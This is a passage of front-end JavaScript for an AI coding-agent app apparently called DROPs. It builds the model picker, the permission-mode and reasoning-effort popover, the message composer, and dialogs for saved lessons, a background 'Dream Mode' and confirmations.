  const footBtn = h('button', 'om-row mm-settings');
  footBtn.type = 'button';
  footBtn.innerHTML = `${icon('settings', 'sm')}<span>Manage providers</span>`;
  footBtn.onclick = () => { closeModelMenu?.(); Panels.openSettings('providers'); };
  footer.append(footBtn, refresh);
  menu.appendChild(footer);

  const listeners = new AbortController();
  const position = () => {
    if (!anchor.getClientRects().length || !composer.getClientRects().length) { closeModelMenu?.(); return; }
    const gap = 8;
    const top = (titlebar?.getBoundingClientRect().bottom || 0) + gap;
    const viewportBottom = innerHeight - gap;
    const frame = composer.getBoundingClientRect();
    const trigger = anchor.getBoundingClientRect();
    // Prefer the space above the question dock. In a short window, give the list room to scroll.
    const bottom = Math.min(viewportBottom, Math.max(frame.top - gap, top + 224));
    const left = Math.max(gap, frame.left + gap);
    const right = Math.min(innerWidth - gap, frame.right - gap);
    menu.style.maxHeight = `${Math.min(420, bottom - top)}px`;
    menu.style.maxWidth = `${right - left}px`;
    menu.style.bottom = `${innerHeight - bottom}px`;
    menu.style.left = `${Math.max(left, Math.min(trigger.left, right - menu.offsetWidth))}px`;
  };
  const observer = new ResizeObserver(position);
  closeModelMenu = (restoreFocus = false) => {
    listeners.abort();
    observer.disconnect();
    menu.remove();
    anchor.setAttribute('aria-expanded', 'false');
    closeModelMenu = undefined;
    if (restoreFocus) anchor.focus({ preventScroll: true });
  };
  document.body.appendChild(menu);
  anchor.setAttribute('aria-expanded', 'true');
  position();
  if (!menu.isConnected) return;
  observer.observe(composer);
  if (titlebar) observer.observe(titlebar);
  window.addEventListener('resize', position, { signal: listeners.signal });
  document.addEventListener('pointerdown', (e) => {
    if (!menu.contains(/** @type {Node} */ (e.target)) && !anchor.contains(/** @type {Node} */ (e.target))) closeModelMenu?.();
  }, { signal: listeners.signal });
  document.addEventListener('keydown', (e) => {
    if (e.key !== 'Escape') return;
    e.preventDefault();
    e.stopPropagation();
    closeModelMenu?.(true);
  }, { capture: true, signal: listeners.signal });
  searchInput.focus({ preventScroll: true });
}
window.openModelMenu = openModelMenu;
// Permission mode and reasoning effort popover.
let cleanupOptsMenu;
function openOptsMenu(anchor) {
  closeModelMenu?.();
  if ($('.opts-menu.opts-panel')) { closeOptsMenu(); return; }
  const btn = (anchor && anchor.nodeType === 1 ? anchor : null) || $('#optsBtn');
  const keyboardOpened = btn.matches(':focus-visible');
  const menu = h('div', 'opts-menu opts-panel');
  menu.setAttribute('role', 'menu');
  const o = currentOpts();
  const efforts = [...$('#effortSel').options].map((x) => x.value);
  const effortLabel = (value) => value === 'xhigh' ? 'Extra high' : value.charAt(0).toUpperCase() + value.slice(1);
  const effortProgress = (value) => `${Math.max(0, efforts.indexOf(value)) / Math.max(1, efforts.length - 1) * 100}%`;

  const selectedMode = ['review', 'spec'].includes(o.mode) ? 'plan' : o.mode;
  const legacyMode = { ask: 'Ask first', 'auto-edit': 'Auto edit', review: 'Review', spec: 'Spec-First' }[o.mode];
  const modeSummary = legacyMode ? `This session uses ${legacyMode}.` : MODES[selectedMode]?.desc;
  const modesHtml = Object.entries(MODES).map(([k, m]) => {
    const selected = k === selectedMode;
    return `
      <button type="button" class="perm-option${selected ? ' on' : ''}" data-mode="${k}" role="menuitemradio" aria-checked="${selected}" aria-labelledby="permission-label-${k}" aria-describedby="permission-summary-${k}" title="${esc(m.detail)}">
        <span class="perm-option-icon" aria-hidden="true">${icon(m.icon, 'sm')}</span>
        <span class="perm-option-copy">
          <span id="permission-label-${k}">${m.label}</span>
          <span class="perm-summary" id="permission-summary-${k}">${esc(selected ? modeSummary : m.desc)}</span>
        </span>
        ${selected ? `<span class="perm-check" aria-hidden="true">${icon('check', 'sm')}</span>` : ''}
      </button>`;
  }).join('');

  menu.innerHTML = `
    <div class="perm-section">
      <div class="perm-head">Permission mode</div>
      <div class="perm-options">${modesHtml}</div>
      ${modeSummary && !MODES[selectedMode] ? `<p class="perm-legacy-summary">${esc(modeSummary)}</p>` : ''}
    </div>
    <div class="effort-section">
      <div class="effort-head">
        <div class="effort-title" id="permission-effort-title">Reasoning effort</div>
        <span class="effort-current" aria-hidden="true">${esc(effortLabel(o.effort))}</span>
      </div>
      <div class="effort-steps" role="radiogroup" aria-labelledby="permission-effort-title" style="--effort-progress:${effortProgress(o.effort)}">
        ${efforts.map((ev) => {
          return `<button type="button" class="effort-step" data-effort="${ev}" role="radio" aria-checked="${ev === o.effort}" aria-label="${effortLabel(ev)}" title="${esc(`${effortLabel(ev)}: ${EFFORT_DESCS[ev] || ''}`)}">
            <span class="effort-dot" aria-hidden="true"></span>
          </button>`;
        }).join('')}
      </div>
      <div class="effort-ends" aria-hidden="true"><span>Faster</span><span>Smarter</span></div>
    </div>`;

  $$('[data-mode]', menu).forEach((b) => (b.onclick = () => {
    setMode(b.dataset.mode);
    persistOpts();
    closeOptsMenu();
    $('#input').focus();
  }));
  $$('[data-effort]', menu).forEach((b) => (b.onclick = () => {
    const val = b.dataset.effort;
    $('#effortSel').value = val;
    setMode(currentOpts().mode);
    persistOpts();
    $('.effort-current', menu).textContent = effortLabel(val);
    $('.effort-steps', menu).style.setProperty('--effort-progress', effortProgress(val));
    $$('[data-effort]', menu).forEach((el) => {
      el.setAttribute('aria-checked', String(el.dataset.effort === val));
    });
  }));

  const wrap = $('.composer-wrap');
  const titlebar = $('.titlebar');
  const positionMenu = () => {
    if (!wrap.getClientRects().length || !btn.getClientRects().length) { closeOptsMenu(); return; }
    const gap = 8;
    const bounds = wrap.getBoundingClientRect();
    const anchorBounds = btn.getBoundingClientRect();
    const top = titlebar.getBoundingClientRect().bottom + gap;
    // The approval dock is part of the composer wrap. Anchor to the trigger so the menu can overlap it.
    const bottom = Math.min(window.innerHeight - gap, anchorBounds.top - gap);
    menu.style.maxHeight = `${Math.max(0, Math.min(520, bottom - top))}px`;
    menu.style.bottom = `${window.innerHeight - bottom}px`;

    const left = Math.max(gap, bounds.left + gap);
    const right = Math.min(window.innerWidth - gap, bounds.right - gap);
    menu.style.maxWidth = `${right - left}px`;
    menu.style.left = `${Math.max(left, Math.min(anchorBounds.left, right - menu.offsetWidth))}px`;
  };
  const observer = new ResizeObserver(positionMenu);
  cleanupOptsMenu = () => {
    observer.disconnect();
    window.removeEventListener('resize', positionMenu);
    btn.setAttribute('aria-expanded', 'false');
  };
  document.body.appendChild(menu);
  btn.setAttribute('aria-expanded', 'true');
  positionMenu();
  if (!menu.isConnected) return;
  observer.observe(wrap);
  observer.observe(titlebar);
  window.addEventListener('resize', positionMenu);
  document.addEventListener('mousedown', outsideOpts);
  document.addEventListener('keydown', escOpts, true);
  if (keyboardOpened) ($('.perm-option.on', menu) || $('.perm-option', menu))?.focus();
}
window.openOptsMenu = openOptsMenu;
function closeOptsMenu() {
  $('.opts-menu.opts-panel')?.remove();
  cleanupOptsMenu?.();
  cleanupOptsMenu = undefined;
  document.removeEventListener('mousedown', outsideOpts);
  document.removeEventListener('keydown', escOpts, true);
}
function outsideOpts(e) { if (!(/** @type {Element} */ (e.target)).closest('.opts-menu, #optsBtn, #homeModeBtn')) closeOptsMenu(); }
function escOpts(e) {
  if (e.key !== 'Escape') return;
  e.stopPropagation();
  const trigger = $('#optsBtn[aria-expanded="true"], #homeModeBtn[aria-expanded="true"]');
  closeOptsMenu();
  trigger?.focus();
}
function currentOpts() {
  // While DROPs starts, a control can still be empty: the saved choice counts, never a blank.
  const s = S.settings || {};
  return { model: $('#modelSel').value || s.defaultModel || 'auto', effort: $('#effortSel').value || s.effort || 'high', mode: $('#modeSeg button.on')?.dataset.mode || s.mode || 'ask' };
}
function persistOpts() {
  const v = currentView(); const o = currentOpts();
  syncPills();
  if (v) {
    if (v.lastModelRequest && v.lastModelRequest.model !== o.model) v.lastModelRequest = null;
    Object.assign(v.data, o); api.setSessionOptions(v.id, o);
  }
  Object.assign(S.settings, { defaultModel: o.model, effort: o.effort, mode: o.mode });
  api.setSettings({ defaultModel: o.model, effort: o.effort, mode: o.mode });
  Panels.renderStatus();
}
async function stopCurrentRun() {
  const v = currentView();
  if (!v?.busy || v.stopping) return;
  v.stopping = true;
  const previousLabel = v.workLabel;
  setWorking(v, true, 'Stopping');
  updateComposer();
  try {
    const result = await api.stop(v.id);
    if (result === false || result?.error) throw new Error(result?.error || 'Could not stop the task');
  } catch (error) {
    v.stopping = false;
    if (v.busy) setWorking(v, true, previousLabel);
    if (currentView() === v) { updateComposer(); toast(error.message || 'Could not stop the task'); }
  }
}
function updateComposer() {
  const v = currentView();
  const busy = !!v?.busy;
  const hasText = !!$('#input').value.trim() || S.attachments.length > 0;
  $('#composer').classList.toggle('is-busy', busy);
  if (!busy && v) v.stopping = false;
  $('#stopBtn').hidden = !busy;
  $('#stopBtn').disabled = !!(busy && v?.stopping);
  $('#sendBtn').hidden = busy && !hasText;
  $('#sendBtn').disabled = !hasText;
  const sendKey = !busy && sendWithCtrl() ? 'Ctrl+Enter' : 'Enter';
  const shortcuts = $('#busyChatShortcuts');
  const dict = window.UI_STRINGS?.[S.settings?.uiLanguage] || window.UI_STRINGS?.en || {};
  const hint = dict.busyHint || 'Enter send · Ctrl+Enter queue · Alt+Enter steer';
  const askPh = dict.askPlaceholder || 'Message DROPs…';
  const prompt = $('#busyComposerPrompt');
  shortcuts.hidden = !busy;
  prompt.hidden = !busy;
  if (busy && (shortcuts.textContent !== hint || prompt.firstElementChild?.textContent !== askPh)) {
    shortcuts.textContent = hint;
    prompt.replaceChildren(...[askPh, ...hint.split(' · ')].map((label) => h('span', '', label)));
  }
  $('#sendBtn').title = `${dict.send || 'Send'} (${sendKey})`;
  $('#sendBtn').setAttribute('aria-label', $('#sendBtn').title);
  $('#input').placeholder = askPh;
  $('.plus-send-modes').hidden = !busy;
  $('#queueMessageBtn .pm-label').textContent = dict.queueMessage || 'Queue';
  $('#steerMessageBtn .pm-label').textContent = dict.steerMessage || 'Steer';
  for (const button of $$('.plus-send-modes button')) button.disabled = !hasText;
  updateCtxMentions();
}

let composerDraftKey;
const composerDrafts = new Map();
function clearComposerDrafts() {
  composerDrafts.clear();
  $('#input').value = '';
  S.attachments = [];
  renderAttachments();
}
function syncComposerDraft(v) {
  const next = JSON.stringify([S.project, v?.id || null]);
  if (next === composerDraftKey) return;
  const input = $('#input');
  if (composerDraftKey != null) {
    if (input.value || S.attachments.length) composerDrafts.set(composerDraftKey, { text: input.value, images: S.attachments });
    else composerDrafts.delete(composerDraftKey);
  }
  composerDraftKey = next;
  const draft = composerDrafts.get(next);
  composerDrafts.delete(next);
  input.value = draft?.text || '';
  S.attachments = draft?.images || [];
  autosize(); renderAttachments();
}

function resendPrompt(v, prompt) {
  if (v.busy) { toast('Wait for the agent to finish.'); return; }
  if (!prompt) { toast('This turn’s original message is unavailable.'); return; }
  return doSend(v, prompt.text, prompt.images || []);
}

function restoreComposerPrompt(v, prompt) {
  if (v.id !== S.current) return;
  const input = $('#input');
  input.value = [input.value, prompt.text].filter(Boolean).join('\n\n');
  S.attachments.push(...(prompt.images || []));
  autosize(); renderAttachments(); updateComposer(); input.focus();
}

function updateCtxMentions() {
  const box = $('#ctxMentions');
  const t = $('#input');
  if (!box || !t) return;
  const tokens = [];
  const seen = new Set();
  for (const m of (t.value || '').matchAll(/(?:^|\s)(@[^\s@]+)/g)) {
    const tok = m[1];
    if (!seen.has(tok) && tok.length > 1) { seen.add(tok); tokens.push(tok); }
  }
  box.innerHTML = '';
  box.hidden = !tokens.length;
  for (const tok of tokens.slice(0, 8)) {
    const chip = h('span', 'ctx-chip');
    const ic = tok === '@git' || tok === '@diff' ? 'branch' : tok === '@terminal' ? 'terminal' : tok === '@errors' ? 'alert' : tok.startsWith('@folder:') ? 'folder' : tok.startsWith('@url:') ? 'globe' : tok === '@codebase' ? 'search' : 'file';
    chip.innerHTML = `${icon(ic, 'xs')}<span class="ctx-tok"></span><button type="button" class="ctx-x" title="Remove context">${icon('x', 'xs')}</button>`;
    $('.ctx-tok', chip).textContent = tok;
    $('.ctx-x', chip).onclick = () => {
      const escTok = tok.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      t.value = t.value.replace(new RegExp(`(^|\\s)${escTok}(?=\\s|$)`, 'g'), '$1').replace(/\s{2,}/g, ' ').trimStart();
      autosize(); updateComposer(); t.focus();
    };
    box.appendChild(chip);
  }
}

function insertComposerTrigger(token) {
  const t = $('#input');
  if (!t) return;
  t.focus();
  if (token.startsWith('/')) {
    t.value = token;
    t.selectionStart = t.selectionEnd = token.length;
  } else {
    const start = t.selectionStart ?? t.value.length;
    const end = t.selectionEnd ?? start;
    const before = t.value.slice(0, start);
    const pad = before && !/\s$/.test(before) ? ' ' : '';
    const ins = pad + token;
    t.value = before + ins + t.value.slice(end);
    const pos = start + ins.length;
    t.selectionStart = t.selectionEnd = pos;
  }
  autosize();
  updateComposer();
  t.dispatchEvent(new Event('input', { bubbles: true }));
}

(() => {
  const plusBtn = $('#plusBtn');
  const plusMenu = $('#plusMenu');
  if (plusBtn && plusMenu) {
    const items = () => [...plusMenu.querySelectorAll('.plus-item:not(:disabled)')].filter((item) => !item.closest('[hidden]'));
    const closePlus = (returnFocus = false) => {
      if (plusMenu.hidden) return;
      plusMenu.hidden = true;
      plusBtn.setAttribute('aria-expanded', 'false');
      if (returnFocus) plusBtn.focus();
    };
    const openPlus = (focusFirst = false) => {
      plusMenu.hidden = false;
      plusBtn.setAttribute('aria-expanded', 'true');
      if (focusFirst) items()[0]?.focus();
    };
    plusBtn.addEventListener('click', (e) => {
      e.stopPropagation();
      if (plusMenu.hidden) openPlus(false); else closePlus(false);
    });
    plusBtn.addEventListener('keydown', (e) => {
      if (e.key === 'ArrowDown' || e.key === 'ArrowUp') {
        e.preventDefault();
        openPlus(false);
        const list = items();
        (e.key === 'ArrowDown' ? list[0] : list[list.length - 1])?.focus();
      } else if (e.key === 'Escape') {
        closePlus(true);
      }
    });
    plusMenu.addEventListener('keydown', (e) => {
      const list = items();
      const idx = list.indexOf(document.activeElement);
      if (e.key === 'Escape') { e.preventDefault(); closePlus(true); }
      else if (e.key === 'ArrowDown') { e.preventDefault(); list[(idx + 1) % list.length]?.focus(); }
      else if (e.key === 'ArrowUp') { e.preventDefault(); list[(idx - 1 + list.length) % list.length]?.focus(); }
      else if (e.key === 'Home') { e.preventDefault(); list[0]?.focus(); }
      else if (e.key === 'End') { e.preventDefault(); list[list.length - 1]?.focus(); }
    });
    plusMenu.addEventListener('click', (e) => {
      const item = (/** @type {Element} */ (e.target)).closest('.plus-item');
      if (!item) return;
      closePlus(false);
      const insert = item.getAttribute('data-insert');
      if (insert) insertComposerTrigger(insert);
    });
    document.addEventListener('click', (e) => {
      if (!plusMenu.hidden && !(/** @type {Element} */ (e.target)).closest('.plus-wrap')) closePlus(false);
    });
  }
})();

// ---------- dialogs ----------
/** Lessons learned: what DROPs remembers from past mistakes. Pending ones are not used until confirmed. */
async function lessonsBox() {
  const o = h('div', 'overlay center');
  const m = h('div', 'modal'); m.style.width = 'min(620px, 94vw)';
  m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true');
  m.innerHTML = `<div class="modal-head"><h2>Lessons learned</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div><div class="modal-body lessons-body"></div>`;
  const body = $('.lessons-body', m);
  const paint = (list) => {
    body.innerHTML = '';
    body.appendChild(h('p', 'muted', 'DROPs remembers these rules from its past mistakes and applies them in every project. Add your own permanent rule below or remove any rule that is wrong.'));
    const addRow = h('div', 'lesson-add');
    addRow.innerHTML = `<input class="input" placeholder="Add a rule (e.g. Always use pnpm instead of npm in monorepos)…"><button type="button" class="btn sm primary">Add rule</button>`;
    const addInp = $('input', addRow), addBtn = $('button', addRow);
    const submitAdd = async () => {
      const txt = addInp.value.trim();
      if (!txt) return;
      const r = await api.lessonsAdd?.(txt);
      if (r?.error) { toast(r.error); return; }
      addInp.value = '';
      paint(r?.list || await api.lessonsList());
      toast('Lesson added');
    };
    addBtn.onclick = submitAdd;
    addInp.onkeydown = (e) => { if (e.key === 'Enter') { e.preventDefault(); submitAdd(); } };
    body.appendChild(addRow);
    if (!list.length) { body.appendChild(h('div', 'empty', 'No lessons yet.')); return; }
    for (const l of list) {
      const r = h('div', 'lesson-row');
      r.innerHTML = `<span class="chip-st ${l.active ? 'on' : ''}"></span><span class="lt"></span><span class="lm"></span><button class="icon-btn" title="Remove">${icon('trash', 'xs')}</button>`;
      $('.chip-st', r).textContent = l.active ? 'Active' : 'Pending';
      $('.lt', r).textContent = l.text;
      $('.lm', r).textContent = `${l.source === 'agent' ? 'active rule' : 'noticed automatically'} · seen ${l.count || 1}×`;
      $('button', r).onclick = async () => paint(await api.lessonsRemove(l.text));
      body.appendChild(r);
    }
  };
  paint(await api.lessonsList());
  const f = h('div', 'modal-foot'); const close = h('button', 'btn primary', 'Done'); f.appendChild(close); m.appendChild(f);
  o.appendChild(m); document.body.appendChild(o);
  const release = trapFocus(m);
  const done = () => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); };
  const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); done(); } };
  document.addEventListener('keydown', onEsc, true);
  close.onclick = done; $('.modal-close', m).onclick = done; o.onclick = (e) => { if (e.target === o) done(); };
  close.focus();
}

/** Dream Mode: the last Morning Brief for this project, and a button to run a cycle now. */
async function dreamBox() {
  if (!S.project) { toast('Open a project first.'); return; }
  const project = S.project;
  const o = h('div', 'overlay center');
  const m = h('div', 'modal'); m.style.width = 'min(620px, 94vw)';
  m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true'); m.setAttribute('aria-label', 'Dream Mode');
  m.innerHTML = `<div class="modal-head"><h2>Dream Mode</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div><div class="modal-body dream-body"></div>`;
  const body = $('.dream-body', m);
  const paint = (brief, note = '') => {
    body.replaceChildren();
    body.appendChild(h('p', 'muted', 'While DROPs is open and idle, Dream checks this project about every six hours on a copy: it reruns a flaky-test command, tries a mutation probe, and reviews lessons. It never changes your files.'));
    if (note) body.appendChild(h('p', 'dream-note', note));
    if (!brief) { body.appendChild(h('div', 'empty', 'No Morning Brief yet for this project.')); return; }
    body.appendChild(h('p', 'muted', `Last brief: ${new Date(brief.ts).toLocaleString()}`));
    const ul = h('ul', 'dream-summary');
    for (const line of String(brief.summary || '').split(' | ').filter(Boolean)) ul.appendChild(h('li', '', line));
    body.appendChild(ul);
  };
  paint(await api.dreamBrief(project).catch(() => null));
  const f = h('div', 'modal-foot');
  const run = h('button', 'btn', 'Run now'); run.type = 'button';
  const close = h('button', 'btn primary', 'Done'); close.type = 'button';
  f.append(run, close); m.appendChild(f);
  o.appendChild(m); document.body.appendChild(o);
  const release = trapFocus(m);
  const done = () => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); };
  const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); done(); } };
  document.addEventListener('keydown', onEsc, true);
  run.onclick = async () => {
    run.disabled = true; run.textContent = 'Running…';
    try {
      const r = await api.dreamRun(project);
      paint(r?.skipped ? await api.dreamBrief(project) : r, r?.skipped ? `Skipped: ${r.reason}.` : 'Cycle finished.');
    } catch (e) { paint(await api.dreamBrief(project).catch(() => null), `Dream failed: ${e.message}`); }
    run.disabled = false; run.textContent = 'Run now';
  };
  close.onclick = done; $('.modal-close', m).onclick = done; o.onclick = (e) => { if (e.target === o) done(); };
  close.focus();
}

function confirmBox(title, text, okLabel = 'Continue') {
  return new Promise((res) => {
    const o = h('div', 'overlay center');
    const m = h('div', 'modal'); m.style.width = 'min(460px, 92vw)';
    m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true');
    m.innerHTML = `<div class="modal-head"><h2>${esc(title)}</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div><div class="modal-body" style="padding-top:14px;color:var(--text-2);white-space:pre-line">${esc(text)}</div>`;
    const f = h('div', 'modal-foot'); const no = h('button', 'btn', 'Cancel'); const yes = h('button', 'btn primary', okLabel);
    f.append(no, yes); m.appendChild(f); o.appendChild(m); document.body.appendChild(o);
    const release = trapFocus(m);
    const done = (r) => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); res(r); };
    const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); done(false); } };
    document.addEventListener('keydown', onEsc, true);
    no.onclick = () => done(false); $('.modal-close', m).onclick = () => done(false);
    yes.onclick = () => done(true); o.onclick = (e) => { if (e.target === o) done(false); };
    if (/delete|discard|revert|remove|clear|reset/i.test(String(okLabel || ''))) no.focus();
    else yes.focus();
  });
}
let toastTimer;
function toast(msg) {
  let t = $('#toast');
  if (!t) { t = h('div', 'toast'); t.id = 'toast'; t.setAttribute('role', 'status'); t.setAttribute('aria-live', 'polite'); document.body.appendChild(t); }
  t.textContent = msg; t.hidden = false;
  clearTimeout(toastTimer); toastTimer = setTimeout(() => (t.hidden = true), 2600);
}
